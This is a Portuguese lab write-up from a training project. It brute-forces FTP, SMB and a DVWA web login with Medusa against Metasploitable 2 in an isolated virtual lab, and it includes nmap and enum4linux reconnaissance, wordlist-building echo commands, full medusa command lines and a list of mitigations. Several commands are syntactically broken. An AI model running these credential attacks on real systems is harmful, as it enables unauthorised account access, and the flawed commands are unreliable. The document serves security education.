# projeto-pratico-kali-linux-DIO

# Simulação de Ataques de Força Bruta com Medusa

Projeto prático desenvolvido para simular ataques de força bruta em ambiente controlado e estudar medidas de prevenção contra esse tipo de ameaça.

> **Aviso Ético:** Todos os testes descritos neste repositório foram realizados exclusivamente em ambiente de laboratório local e isolado, utilizando máquinas virtuais próprias, apenas para fins educacionais.

## Ambiente e Ferramentas
- **Atacante:** Kali Linux com `Medusa`
- **Alvos:** Metasploitable 2 e DVWA
- **Virtualização:** [VirtualBox / VMware]

---

## Cenários Testados

### 1. Ataque ao serviço FTP
- **Objetivo:** Testar credenciais contra o servidor FTP do alvo.
- **Preparo:**
  Antes de efetuar o ataque, verifiquei as conectividades com o:
    ping -c 3 192.168.56.101. 
  Após, verifiquei a disponibilidade de serviços através do NMAP:
    nmap -sV -p 21,22,80,445,139 192.168.56.101
  Em seguida, com a checagem das portas abertas e a conferência se o FTP estava ativo, crie arquivos com usuário e senha através dos seguintes comandos:
    echo -e "user\nmsfadmin\nadmin\nroot" > user.txt
    echo -e "123456\npassword\nqwerty\nmsfadmin > pass.txt

  Após os procedimentos mencionados acima, iniciei o processo de ataque com o MEDUSA.
  
- **Comando utilizado:**
    medusa -h 192.168.56.101 -U user.txt -P pass.txt -M ftp -t 6
- **Resultado:** Foi encontrado 1 combinação de usuário e senha, em seguida validei o login e senha através do próprio terminal.


### 2. Ataque ao serviço SMB
- **Objetivo:** Testar enumeração/força bruta de acesso ao compartilhamento SMB.
- **Comando utilizado:**
 Após a enumeração de usuário com o comando:
    enum4linux -a 192.168.56.101 | tee enum4_output.txt
Efetuei também a criação dos arquivos de usuário e senha, com os comandos:
    echo -e "user\nmsfadmin\nservice" Vsmb_user.txt
    echo -e "password\n123456\nWelcome123\nmsfadmin > senhas_spray.txt
  Iniciei o ataque com o Medusa:
    medusa -h 192.168.56.101 -U smb_user.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
- **Resultado:** conta encontrada


### 3. Ataque ao formulário web (DVWA)
- **Objetivo:** Simular força bruta na página de login do DVWA.
- **Comando utilizado:**
 Além dos comandos de criação de arquivos para usuário e senha, efetuei o comando através do MEDUSA:
    medusa -h 192.168.56.101 -U user.txt -P pass.txt -M http \ -m PAGE: '/dvwa/login.php' \ -m FORM: 'username=^USER^&password=^pass^&Login=Login' \ -m 'FAIL=Loginfailed' -t 6
- **Resultado:** Durante a simulação de ataque ao formulário de autenticação do DVWA, foram realizadas tentativas automatizadas de login para observar o comportamento da aplicação diante de diferentes combinações de usuário e senha.
Foi possível analisar as respostas apresentadas pelo sistema e compreender como a aplicação se comporta diante de tentativas de autenticação.
- 

---

## Medidas de Prevenção e Mitigação
Para evitar esses ataques em ambientes reais, as principais defesas são:
- **Política de senhas fortes:** evitar senhas comuns ou presentes em wordlists públicas.
- **Bloqueio por tentativas (Rate Limiting / Account Lockout):** limitar tentativas de login seguidas (ex.: usar `Fail2Ban` para FTP/SMB e bloqueio temporário ou CAPTCHA em formulários web).
- **Autenticação Multifator (MFA):** adiciona uma camada extra além da senha.
- **Desativar protocolos inseguros ou restringir acesso:** evitar expor FTP/SMB diretamente na rede e usar VPN ou firewall para limitar quem pode tentar autenticar.
